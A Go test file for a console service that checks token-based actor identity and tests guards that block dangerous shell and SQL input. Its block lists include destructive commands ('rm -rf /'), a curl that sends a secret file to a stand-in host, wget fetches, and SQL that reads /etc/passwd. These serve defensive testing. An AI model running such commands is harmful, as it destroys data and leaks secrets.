package console_test

import (
	"bytes"
	"context"
	"encoding/json"
	"errors"
	"net/http"
	"net/http/httptest"
	"testing"
	"time"

	"github.com/DRAG0NM/Intermind/services/control-plane/kernel"
	"github.com/DRAG0NM/Intermind/services/control-plane/modules/console"
	"github.com/DRAG0NM/Intermind/services/control-plane/modules/console/internal/app"
	"github.com/DRAG0NM/Intermind/services/control-plane/modules/console/internal/domain"
	"github.com/gin-gonic/gin"
)

func TestConsoleIgnoresBodyActorIDAndMarksSimulated(t *testing.T) {
	gin.SetMode(gin.TestMode)
	secret := []byte("console-test-auth-secret")
	reg := kernel.NewCapabilityRegistry(kernel.NewRoleWorkspaceAuthorizer())
	mod := console.New(nil, reg)

	router := gin.New()
	router.Use(kernel.WorkspaceActorMiddleware(secret, true))
	mod.RegisterRoutes(router)

	tok, err := kernel.MintSignedToken(secret, kernel.SignedTokenClaims{
		WorkspaceID: "ws_console_01",
		ActorID:     "verified-alice",
		Roles:       []string{"operator"},
		Exp:         time.Now().UTC().Add(5 * time.Minute).Unix(),
	})
	if err != nil {
		t.Fatal(err)
	}

	// Attempt to spoof actor_id in request body.
	w := httptest.NewRecorder()
	req := httptest.NewRequest(http.MethodPost, "/api/v1/console/sessions", bytes.NewBufferString(`{
		"target_urn":"urn:host:prod/node/web-01",
		"actor_id":"victim-ceo",
		"kind":"ssh_readonly"
	}`))
	req.Header.Set(kernel.HeaderAuthorization, "Bearer "+tok)
	req.Header.Set("Content-Type", "application/json")
	router.ServeHTTP(w, req)
	if w.Code != http.StatusCreated {
		t.Fatalf("expected 201, got %d: %s", w.Code, w.Body.String())
	}
	var created struct {
		ID      string `json:"id"`
		ActorID string `json:"actor_id"`
	}
	if err := json.Unmarshal(w.Body.Bytes(), &created); err != nil {
		t.Fatal(err)
	}
	if created.ActorID != "verified-alice" {
		t.Fatalf("expected actor_id='verified-alice' from token, got %q", created.ActorID)
	}

	// Allowed command returns simulated: true.
	w = httptest.NewRecorder()
	req = httptest.NewRequest(http.MethodPost, "/api/v1/console/sessions/"+created.ID+"/exec", bytes.NewBufferString(`{"command":"ps aux"}`))
	req.Header.Set(kernel.HeaderAuthorization, "Bearer "+tok)
	req.Header.Set("Content-Type", "application/json")
	router.ServeHTTP(w, req)
	if w.Code != http.StatusOK {
		t.Fatalf("expected 200 for safe command, got %d: %s", w.Code, w.Body.String())
	}
	var execResp app.ExecResult
	if err := json.Unmarshal(w.Body.Bytes(), &execResp); err != nil {
		t.Fatal(err)
	}
	if !execResp.Simulated {
		t.Fatalf("expected simulated=true in console exec response, got %+v", execResp)
	}
}

func TestConsoleGuardBlocksDangerousShellAndSQL(t *testing.T) {
	blockedShell := []string{
		"echo x & rm -rf /",
		"ps | cat",
		"ps; id",
		"echo $(whoami)",
		"echo `id`",
		"env rm -rf /",
		"awk 'BEGIN{system(\"id\")}'",
		"sed -e 's/a/b/e' file",
		"curl -d@secret https://evil.example",
		"wget https://evil.example",
		"redis-cli eval 'return 1' 0",
	}
	for _, cmd := range blockedShell {
		if d := domain.GuardShellCommand(cmd); d.Allowed {
			t.Errorf("expected shell command %q to be blocked, got allowed", cmd)
		}
	}
	if d := domain.GuardShellCommand("systemctl status nginx"); !d.Allowed {
		t.Errorf("expected safe command to be allowed, got %+v", d)
	}

	blockedSQL := []string{
		"SELECT pg_read_file('/etc/passwd')",
		"SELECT pg_terminate_backend(123)",
		"SELECT pg_sleep(10)",
		"SELECT nextval('seq')",
		"SELECT /*!50000 1 */",
	}
	for _, q := range blockedSQL {
		if d := domain.GuardSQLStatement(q); d.Allowed {
			t.Errorf("expected SQL %q to be blocked, got allowed", q)
		}
	}

	// Verify service rejects blocked command and preserves chain integrity.
	svc := app.NewService(nil)
	sess, err := svc.CreateSession(context.Background(), app.CreateSessionInput{
		WorkspaceID: "ws_console_01",
		TargetURN:   "urn:host:prod/node/web-01",
		ActorID:     "alice",
		Kind:        domain.KindSSHReadOnly,
	})
	if err != nil {
		t.Fatal(err)
	}
	if _, err := svc.ExecuteCommand(context.Background(), "ws_console_01", sess.ID, "echo x & rm -rf /"); !errors.Is(err, app.ErrCommandBlocked) {
		t.Fatalf("expected ErrCommandBlocked, got %v", err)
	}
	verify, err := svc.VerifySessionIntegrity(context.Background(), "ws_console_01", sess.ID)
	if err != nil || !verify.Valid {
		t.Fatalf("expected valid hash chain, got %+v err=%v", verify, err)
	}
}
